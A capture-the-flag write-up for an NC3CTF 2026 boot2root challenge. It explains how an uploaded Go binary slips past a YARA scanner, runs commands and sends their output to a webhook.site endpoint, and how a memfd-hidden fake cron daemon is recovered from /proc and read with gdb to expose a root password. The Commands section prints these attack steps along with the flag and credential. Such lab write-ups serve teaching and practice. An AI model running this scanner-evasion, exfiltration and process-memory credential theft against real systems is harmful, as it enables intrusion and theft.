# Offensiv julelogistik 2: Gremlin i nisseklæder — writeup

| | |
| --- | --- |
| CTF | NC3CTF 2026 |
| CTFd id | 3 |
| Category | Boot2root (tag hard,malware) |
| Difficulty | hard (also tagged `malware`) |
| Points | 808 live (1000 initial, 50 decay, 100 minimum; first solve) |
| Flag | `NC3{d3l3t3d_b1n4r13s_l1v3_0n_1n_pr0c_m3m}` |

## Premise

The team already has a shell on the Offensiv Julelogistik exam server from
*Offensiv julelogistik 1: Eksamen* (id 2, same container). The text warns that gremlins are about,
and the target is root on a Debian box where the only listener is the Flask app on `0.0.0.0:1337`.

## Mechanism

### The foothold

`/app/app.py` accepts `POST /submit` with a multipart `binary` field. A submission must start with
`\x7fELF` and be at most 2 MB. The upload is saved by `NamedTemporaryFile(delete=False,
suffix=".elf", dir="/tmp/submissions")`, scanned with `yara_x` over `/app/yara_rules/*.yar`, and
if it is clean it is run as julenisse:

```python
subprocess.Popen(["sudo", "/usr/local/bin/run_as_julenisse", filepath], start_new_session=True)
```

`/usr/local/bin/run_as_julenisse` resolves the path with `realpath -m`, requires it to be under
`/tmp/submissions`, `chmod 755` it and `exec runuser -u julenisse --`. The submission file
survives, so a known-clean ELF can be re-run by path without another upload. `yara_x` matching is
sensitive to file layout, so the executed or blocked verdict changes between rebuilds of the same
payload.

The driver `bin/ojl` writes the payload configuration into `solver/gift/config_gen.go`, builds a
small stripped Go binary, uploads it, and reads the result back from a webhook.site token. The
payload prints a marker `OJL<unixnano>` first, which is how the driver finds its own report.

### The gremlin in the nisse suit

`ps` shows a plausible daemon at PID 13:

```
root          13  0.0  0.0   4688  1712 ?        Ss   cron -f -P
```

It is not cron. `readlink /proc/13/exe` reports `/memfd:xmas_c2 (deleted)`, and the binary copied
out of `/proc/13/exe` is 16792 bytes, PIE, dynamically linked, not stripped, from `xmas_daemon.c`.
It has three functions:

| Function | What it does |
| --- | --- |
| `is_memfd_exec` | `readlink("/proc/self/exe")` then `strncmp(..., "/memfd:", 7)` |
| `launch_via_memfd` | `memfd_create("xmas_c2")`, copy `/proc/self/exe` into it, `execve("/proc/self/fd/%d")` with argv `{"cron","-f","-P"}` |
| `beacon_loop` | `prctl(PR_SET_NAME,"cron")`, build the beacon packet, `sleep(60)` forever |

So the fake cron name comes from `argv[0]` and the thread name, not from the binary. `main` is
`if (is_memfd_exec()) beacon_loop(); else launch_via_memfd();` and `/root/startup.sh` starts it as
`runuser -u julenisse -- /opt/xmas_daemon &` before `exec su www-data -s /bin/bash -c 'cd /app && python3 /app/app.py'`,
which is why PID 1 is the Flask app and the gremlin's parent is PID 1.

The process runs as uid and gid 1001 with `PPid: 1`, `VmRSS` about 1.6 MB, fd 0 on `/dev/null`,
fd 1 and 2 on pipes, and **fd 3 still open on `/memfd:xmas_c2 (deleted)`** — the memfd region
stays mapped and readable through that descriptor even though the file is unlinked. Its environment
holds nothing but the container environment (`KUBERNETES_SERVICE_*`, `PWD=/app`, `HOME=/home/julenisse`).

### The exfiltration packet

`beacon_loop` never opens a socket, so there is nothing to sniff: the packet is built in place at
runtime in `.bss` (base plus `0x4040`) and the fields are written with byte-at-a-time `movb`
stores, which is why `strings` finds nothing. `bin/beacon` reconstructs those stores from
`objdump -d` output, and ptrace on the live process confirms the same four fields:

```
(gdb) x/s (char*)&pkg        XMAS_C2_CREDS:
(gdb) x/s (char*)&pkg+16     root
(gdb) x/s (char*)&pkg+48     K0ld_jul_m3d_fl3sk3st3g_2026
(gdb) x/s (char*)&pkg+112    Stjalet fra /etc/shadow - CVE-XMAS-2026 - klar til eksfiltrering til Nordpolen HQ
```

That is the whole solve: the gremlin is an exfiltration agent carrying `root`'s password, which it
claims to have taken from `/etc/shadow`. `/etc/shadow` itself is `-rw-r----- root shadow`, and
`gpasswd -a julenisse shadow` is refused because the group has a password, so the gremlin's copy is
the cheap route. `su` accepts the credential and gives a root shell:

```
Password: uid=0(root) gid=0(root) groups=0(root)
-r--------. 1 root root 42 Nov 25 21:01 flag.txt
```

`sudo` is a dead end by comparison: `/etc/sudoers.d/julenisse` holds only
`www-data ALL=(root) NOPASSWD: /usr/local/bin/run_as_julenisse`, so `sudo -S` authenticates
julenisse and never reaches root.

## Commands

```sh
# one command per payload upload; -reuse runs the last good ELF again
U=https://offensiv-julelogistik-1-eksamen-b625dcfdf2cc2e9b-ctf.challs.challenges-nc3ctf.dk
H=REPLACE-WITH-YOUR-UUID   # your own webhook.site endpoint path

./bin/ojl -url $U/ -hook $H -cmd 'ps -eo pid,args; for p in $(seq 1 40); do \
  e=$(readlink /proc/$p/exe 2>/dev/null); [ -n "$e" ] && echo "$p $e"; done'
# 13 /memfd:xmas_c2 (deleted)

./bin/ojl -url $U/ -hook $H -cmd 'cp /proc/13/exe /tmp/xc2; chmod 755 /tmp/xc2; base64 /tmp/xc2'
base64 -d < tmp/ojl/xmas_c2.b64 > work/offensiv-julelogistik-2/xmas_c2
objdump -d work/offensiv-julelogistik-2/xmas_c2 | ./bin/beacon   # rebuilds the movb-built packet

# confirm the packet in the live process
./bin/ojl -url $U/ -hook $H -cmd 'g=$(for p in $(seq 1 60); do \
  case $(readlink /proc/$p/exe 2>/dev/null) in *memfd*) echo $p;; esac; done); \
  cp /proc/$g/exe /tmp/xc2; /usr/bin/gdb -q -batch -ex "x/s (char*)&pkg" \
  -ex "x/s (char*)&pkg+16" -ex "x/s (char*)&pkg+48" -ex "x/s (char*)&pkg+112" -p $g /tmp/xc2'

# root, and the flag
./bin/ojl -url $U/ -hook $H -cmd 'echo K0ld_jul_m3d_fl3sk3st3g_2026 | \
  su - root -c "id; ls -l /root; cat /root/flag.txt"'

./bin/ctf submit 3 'NC3{d3l3t3d_b1n4r13s_l1v3_0n_1n_pr0c_m3m}'
```

## What mattered

- The process name is a lie. Trust `readlink /proc/<pid>/exe` over `ps`, which is exactly the flag
  text: a deleted binary lives on in `proc` memory.
- `memfd_create` plus `execve("/proc/self/fd/N")` keeps a copy of the image reachable at
  `/proc/<pid>/exe` after `/opt/xmas_daemon` is unlinked, so `cp` out of `/proc` recovers the
  malware for offline disassembly.
- The beacon fields are byte stores, not `.rodata` pointers, so `strings` misses them. Reconstruct
  them from the disassembly with `bin/beacon`, then confirm with ptrace rather than trusting one
  method alone.
- Hand gdb the copied binary together with `-p <pid>`, and print `(char*)&pkg` rather than casting:
  `pkg` has no debug type, and a literal `0x4040` only works when the PIE base happens to be zero.
- The credential is static loot, not a per-instance value, so it survives instance restarts.
- `su` reads root's shadow entry; `sudo` authenticates julenisse against a single NOPASSWD entry,
  so only `su` reaches root here.

## Artifacts

- `work/offensiv-julelogistik-2/xmas_c2` — the gremlin, recovered from `/proc/<pid>/exe`
- `tmp/ojl/xmas_c2.b64`, `tmp/ojl/beacon.txt` — transfer copy and the reconstructed beacon packet
- `solver/ojl` and `solver/gift` — driver and uploaded payload; `-reuse` and `-wait` were added here
- `tools/go/beacon` — reconstructs the byte-built beacon packet from `objdump -d`
- `tools/go/julelist` — themed candidate generator, used for the parallel shadow-crack attempt
- `tmp/ojl/` — last good payload (`gift`), wordlists, webhook captures

## Related

- `challenges.md` row 3, Boot2root, hard.
- `challenges/Offensiv_julelogistik_1_Eksamen/writeup.md` — id 2 shares this container, and that
  writeup covers the upload and webhook mechanism in more detail.
